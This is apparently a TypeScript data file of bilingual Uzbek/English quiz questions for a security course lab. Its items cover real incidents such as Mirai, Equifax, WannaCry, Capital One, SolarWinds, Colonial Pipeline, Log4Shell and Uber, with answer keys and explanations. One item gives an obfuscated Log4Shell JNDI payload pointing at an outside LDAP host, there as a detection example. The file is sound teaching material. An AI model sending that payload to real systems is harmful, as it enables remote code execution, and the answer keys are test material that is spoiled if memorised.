// The real-attacks lab's checkpoint: ten questions drawn from this pool, on
// the eight incidents the lab replays and the controls that would stop them.
import type { PoolItem } from "./pools";

const g = (uz: string, en: string) => ({ uz, en });

export const REAL_ATTACKS_POOL: PoolItem[] = [
  {
    ask: g(
      "Mirai botneti IoT qurilmalarga qanday kirgan?",
      "How did the Mirai botnet get into IoT devices?",
    ),
    right: g(
      "Ochiq Telnet orqali zavod login/parollari bilan",
      "Through open Telnet with factory usernames and passwords",
    ),
    wrong: [
      g("Fishing xatlar orqali", "Through phishing emails"),
      g(
        "Firmware yangilanishini soxtalashtirib",
        "By faking a firmware update",
      ),
      g("Bluetooth zaifligi orqali", "Through a Bluetooth flaw"),
    ],
    explain: g(
      "Mirai ~60 ta standart login/parol juftligini sinab, Telnet ochiq qurilmalarga kirgan.",
      "Mirai tried about 60 default username/password pairs on devices with Telnet open.",
    ),
  },
  {
    ask: g(
      "2016-yil 21-oktabrda Twitter va Netflix nima uchun ochilmadi?",
      "Why were Twitter and Netflix unreachable on 21 October 2016?",
    ),
    right: g(
      "Ularning DNS provayderi Dyn botnet DDoS’i ostida qolgan",
      "Their DNS provider, Dyn, was flooded by a botnet DDoS",
    ),
    wrong: [
      g("Ularning serverlari buzilgan", "Their servers were hacked"),
      g("Ma’lumotlar bazalari o‘chirilgan", "Their databases were deleted"),
      g(
        "To‘lov dasturi fayllarni shifrlagan",
        "Ransomware encrypted their files",
      ),
    ],
    explain: g(
      "Saytlar ishlab turgan, lekin DNS ishlamagani uchun brauzerlar ularning manzilini topa olmagan.",
      "The sites were up, but with DNS down browsers couldn’t find their addresses.",
    ),
  },
  {
    ask: g(
      "Equifax hujumida qaysi zaiflikdan foydalanilgan?",
      "Which flaw was used in the Equifax breach?",
    ),
    right: g(
      "Apache Struts’dagi CVE-2017-5638 — Content-Type sarlavhasi orqali kod bajarish",
      "CVE-2017-5638 in Apache Struts — code execution through the Content-Type header",
    ),
    wrong: [
      g("Windows SMBv1 (EternalBlue)", "Windows SMBv1 (EternalBlue)"),
      g("Log4j JNDI qidiruvi", "The Log4j JNDI lookup"),
      g("Zaif administrator paroli", "A weak administrator password"),
    ],
    explain: g(
      "Tuzatish mart boshida chiqqan, lekin nizolar portali may oyida ham yamalmagan edi.",
      "The fix shipped in early March, but the dispute portal was still unpatched in May.",
    ),
  },
  {
    ask: g(
      "Equifax’dagi o‘g‘irlik 76 kun davomida nima sababdan sezilmadi?",
      "Why did the Equifax theft go unnoticed for 76 days?",
    ),
    right: g(
      "Trafik tekshiruvi qurilmasining sertifikati eskirgan, u shifrlangan trafikni ko‘rmagan",
      "The inspection device’s certificate had expired, so it couldn’t see encrypted traffic",
    ),
    wrong: [
      g(
        "Hujumchilar Equifax xodimi bo‘lgan",
        "The attackers were Equifax staff",
      ),
      g("Ma’lumot fleshkada olib chiqilgan", "The data left on a USB stick"),
      g("Equifax jurnallarni umuman yozmagan", "Equifax kept no logs at all"),
    ],
    explain: g(
      "Sertifikat yangilangan kunning o‘zida shubhali trafik ko‘rinib, hujum aniqlangan.",
      "The suspicious traffic showed up the very day the certificate was renewed.",
    ),
  },
  {
    ask: g(
      "WannaCry’ning tarqalishini nima keskin sekinlashtirdi?",
      "What sharply slowed WannaCry’s spread?",
    ),
    right: g(
      "Kodidagi kill-switch domenining ro‘yxatdan o‘tkazilishi",
      "Registering the kill-switch domain found in its code",
    ),
    wrong: [
      g("To‘lovning to‘lanishi", "Victims paying the ransom"),
      g("Internetning o‘chirilishi", "The internet being switched off"),
      g("Antivirus bazalarining yangilanishi", "Antivirus signature updates"),
    ],
    explain: g(
      "Dastur ishlashdan oldin domenni tekshirgan: domen javob bersa, to‘xtagan.",
      "The program checked the domain before running: if it answered, it stopped.",
    ),
  },
  {
    ask: g(
      "WannaCry’dan himoya qiluvchi Microsoft yamog‘i (MS17-010) hujumdan qancha oldin chiqqan?",
      "How long before WannaCry did Microsoft release the protecting patch (MS17-010)?",
    ),
    right: g("Taxminan 2 oy oldin", "About 2 months before"),
    wrong: [
      g("Hujumdan keyin", "After the attack"),
      g("2 kun oldin", "2 days before"),
      g("5 yil oldin", "5 years before"),
    ],
    explain: g(
      "Yamoq 14-martda, hujum 12-mayda. Yamalmagan kompyuterlar qurtning asosiy yoqilg‘isi bo‘ldi.",
      "The patch came on 14 March, the attack on 12 May. Unpatched machines fuelled the worm.",
    ),
  },
  {
    ask: g(
      "Capital One hujumida SSRF nimaga imkon berdi?",
      "What did SSRF let the attacker do in the Capital One breach?",
    ),
    right: g(
      "WAF serverini metadata xizmatidan IAM roli kalitlarini so‘rashga majbur qilish",
      "Make the WAF server ask the metadata service for the IAM role’s keys",
    ),
    wrong: [
      g("Bank xodimlari parollarini o‘g‘irlash", "Steal bank staff passwords"),
      g("Saytga JavaScript joylash", "Inject JavaScript into the site"),
      g("Ma’lumotlar bazasini SQL bilan o‘qish", "Read the database with SQL"),
    ],
    explain: g(
      "169.254.169.254 faqat bulut ichidan ko‘rinadi — shuning uchun so‘rovni bankning o‘z serveri yuborishi kerak edi.",
      "169.254.169.254 is only reachable inside the cloud — so the bank’s own server had to send the request.",
    ),
  },
  {
    ask: g(
      "Capital One’dagi metadata hujumini to‘g‘ridan to‘g‘ri qiyinlashtiradigan AWS yangiligi qaysi?",
      "Which AWS change directly makes the Capital One metadata attack harder?",
    ),
    right: g(
      "IMDSv2 — har bir so‘rovga sessiya tokenini talab qiladi",
      "IMDSv2 — a session token is required on every request",
    ),
    wrong: [
      g("S3 omborlarini qizil rangga bo‘yash", "Colour-coding S3 buckets"),
      g(
        "Bulutda parollarni 8 belgiga cheklash",
        "Limiting cloud passwords to 8 characters",
      ),
      g("HTTP o‘rniga FTP", "FTP instead of HTTP"),
    ],
    explain: g(
      "Oddiy SSRF odatda avval PUT so‘rov yuborib token ololmaydi, shuning uchun IMDSv2 bunday hujumni to‘sadi.",
      "A plain SSRF usually can’t send the PUT request needed for a token, so IMDSv2 blocks it.",
    ),
  },
  {
    ask: g(
      "SolarWinds hujumi qanday turdagi hujum?",
      "What kind of attack was SolarWinds?",
    ),
    right: g(
      "Ta’minot zanjiri hujumi — ishonilgan yangilanish ichida orqa eshik",
      "A supply chain attack — a backdoor inside a trusted update",
    ),
    wrong: [
      g("DDoS hujumi", "A DDoS attack"),
      g("To‘lov dasturi hujumi", "A ransomware attack"),
      g("Fishing kampaniyasi", "A phishing campaign"),
    ],
    explain: g(
      "SUNBURST rasmiy, imzolangan Orion yangilanishi bilan ~18 000 mijozga tarqaldi.",
      "SUNBURST reached about 18,000 customers inside an official, signed Orion update.",
    ),
  },
  {
    ask: g(
      "SUNBURST orqa eshigi o‘rnatilgandan keyin nima qilgan?",
      "What did the SUNBURST backdoor do after installation?",
    ),
    right: g(
      "12–14 kun jim turib, keyin avsvmcloud.com subdomeniga DNS so‘rov yuborgan",
      "Slept 12–14 days, then sent a DNS query for an avsvmcloud.com subdomain",
    ),
    wrong: [
      g("Darhol barcha fayllarni shifrlagan", "Encrypted every file at once"),
      g("Ekranda to‘lov oynasini chiqargan", "Showed a ransom window"),
      g("Tarmoqni DDoS bilan to‘xtatgan", "Took the network down with a DDoS"),
    ],
    explain: g(
      "Sabr va oddiy DNS trafigi uni oylab sezilmas qildi.",
      "Patience and ordinary-looking DNS traffic kept it hidden for months.",
    ),
  },
  {
    ask: g(
      "Colonial Pipeline hujumchilari tarmoqqa qanday kirgan?",
      "How did the Colonial Pipeline attackers get in?",
    ),
    right: g(
      "MFA’siz eski VPN hisobiga sizib chiqqan parol bilan",
      "With a leaked password on an old VPN account without MFA",
    ),
    wrong: [
      g(
        "Quvur nasoslaridagi zaiflik orqali",
        "Through a flaw in the pipeline pumps",
      ),
      g("Zararlangan USB orqali", "Through an infected USB stick"),
      g("Log4Shell orqali", "Through Log4Shell"),
    ],
    explain: g(
      "Hech qanday texnik zaiflik kerak bo‘lmagan — to‘g‘ri parol va ikkinchi omilning yo‘qligi yetarli edi.",
      "No technical flaw was needed — a valid password and no second factor were enough.",
    ),
  },
  {
    ask: g(
      "Colonial Pipeline nima uchun quvurni to‘xtatdi, garchi hujumchilar OT tizimlariga kirmagan bo‘lsa ham?",
      "Why did Colonial shut the pipeline even though the attackers never reached OT?",
    ),
    right: g(
      "Billing (IT) ishlamagan va hujum OT’ga o‘tishidan qo‘rqishgan",
      "Billing (IT) was down and they feared spread to OT",
    ),
    wrong: [
      g(
        "Hujumchilar klapanlarni boshqargan",
        "The attackers controlled the valves",
      ),
      g("Quvur portlagan", "The pipeline exploded"),
      g("FBI buyurgan", "The FBI ordered it"),
    ],
    explain: g(
      "IT va OT yetarlicha ajratilmagani qo‘rquv uchun asos bo‘lgan.",
      "IT and OT weren’t separated enough, which justified the fear.",
    ),
  },
  {
    ask: g(
      "Qaysi satr Log4Shell urinishi?",
      "Which string is a Log4Shell attempt?",
    ),
    right: g(
      "${${lower:j}ndi:ldap://203.0.113.5/a}",
      "${${lower:j}ndi:ldap://203.0.113.5/a}",
    ),
    wrong: [
      g("${price} so‘m", "${price} dollars"),
      g("Mozilla/5.0 (Windows NT 10.0)", "Mozilla/5.0 (Windows NT 10.0)"),
      g(
        "multipart/form-data; boundary=----7d1",
        "multipart/form-data; boundary=----7d1",
      ),
    ],
    explain: g(
      "${lower:j} “j” harfini hosil qiladi — natija ${jndi:ldap://…}. Hujum belgisi — jndi qidiruvi.",
      "${lower:j} produces a “j” — the result is ${jndi:ldap://…}. The sign of the attack is a jndi lookup.",
    ),
  },
  {
    ask: g(
      "Log4Shell’ga qarshi asosiy, ishonchli tuzatish nima?",
      "What is the main, reliable fix for Log4Shell?",
    ),
    right: g(
      "Log4j’ni 2.17.1 yoki undan yangi versiyaga yangilash",
      "Upgrade Log4j to 2.17.1 or newer",
    ),
    wrong: [
      g(
        "WAF’da faqat “${jndi:” ni bloklash",
        "Only block “${jndi:” in the WAF",
      ),
      g("Saytni HTTPS’ga o‘tkazish", "Move the site to HTTPS"),
      g("Jurnallarni o‘chirib qo‘yish", "Turn logging off"),
    ],
    explain: g(
      "Filtr niqoblangan variantlarni o‘tkazib yuboradi; zaif kodni almashtirish kerak.",
      "Filters miss disguised variants; the vulnerable code itself must be replaced.",
    ),
  },
  {
    ask: g(
      "Uber hujumida MFA qanday chetlab o‘tilgan?",
      "How was MFA bypassed in the Uber attack?",
    ),
    right: g(
      "O‘nlab push so‘rov va “IT xizmati” deb yozilgan xabar bilan xodim tasdiqlashga ko‘ndirilgan",
      "Dozens of push prompts plus a message posing as “IT support” got the employee to approve",
    ),
    wrong: [
      g("MFA kodi brute force qilingan", "The MFA code was brute-forced"),
      g("SIM karta almashtirilgan", "A SIM swap"),
      g("MFA serveri buzilgan", "The MFA server was hacked"),
    ],
    explain: g(
      "Bu MFA charchog‘i (push bombing). FIDO2 kalitlari va number matching bunga qarshi turadi.",
      "That’s MFA fatigue (push bombing). FIDO2 keys and number matching resist it.",
    ),
  },
  {
    ask: g(
      "Uber hujumchisi administrator huquqini qayerdan oldi?",
      "Where did the Uber attacker get admin rights?",
    ),
    right: g(
      "Tarmoq papkasidagi PowerShell skriptida ochiq yozilgan PAM admin parolidan",
      "From a PAM admin password written in a PowerShell script on a network share",
    ),
    wrong: [
      g("Windows’dagi yangi zaiflikdan", "From a new Windows flaw"),
      g("Uber direktoridan", "From Uber’s CEO"),
      g("Bulut provayderidan sotib olgan", "Bought from the cloud provider"),
    ],
    explain: g(
      "Kod ichidagi sirlar — klassik xato. Sirlar seyfda saqlanib, ishlash paytida olinishi kerak.",
      "Secrets in code are a classic mistake. They belong in a vault, fetched at run time.",
    ),
  },
  {
    ask: g(
      "Kursdagi sakkiz hujumdan qaysi uchtasi tuzatishi allaqachon chiqqan zaiflik orqali bo‘lgan?",
      "Which three of the eight attacks used a flaw whose fix was already out?",
    ),
    right: g("Equifax, WannaCry, Log4Shell", "Equifax, WannaCry, Log4Shell"),
    wrong: [
      g("Mirai, Uber, Colonial", "Mirai, Uber, Colonial"),
      g("SolarWinds, Capital One, Uber", "SolarWinds, Capital One, Uber"),
      g("Mirai, SolarWinds, Colonial", "Mirai, SolarWinds, Colonial"),
    ],
    explain: g(
      "Yamoqlarni o‘z vaqtida o‘rnatish bu uchala hujumni to‘xtatgan bo‘lardi.",
      "Patching on time would have stopped all three.",
    ),
  },
  {
    ask: g(
      "“Chuqur himoya” (defence in depth) nimani anglatadi?",
      "What does “defence in depth” mean?",
    ),
    right: g(
      "Bir-birini to‘ldiruvchi bir necha himoya qatlami: bittasi o‘tilsa, keyingisi to‘xtatadi",
      "Several layers that back each other up: if one fails, the next one stops the attack",
    ),
    wrong: [
      g(
        "Faqat eng qimmat firewall’ni sotib olish",
        "Buying only the most expensive firewall",
      ),
      g("Serverlarni yer ostiga joylash", "Putting servers underground"),
      g("Parolni juda uzun qilish", "Making the password very long"),
    ],
    explain: g(
      "Hujumchi zanjirning hamma bo‘g‘inidan o‘tishi kerak, himoyachiga bittasini uzish kifoya.",
      "The attacker must pass every link; the defender only has to cut one.",
    ),
  },
];
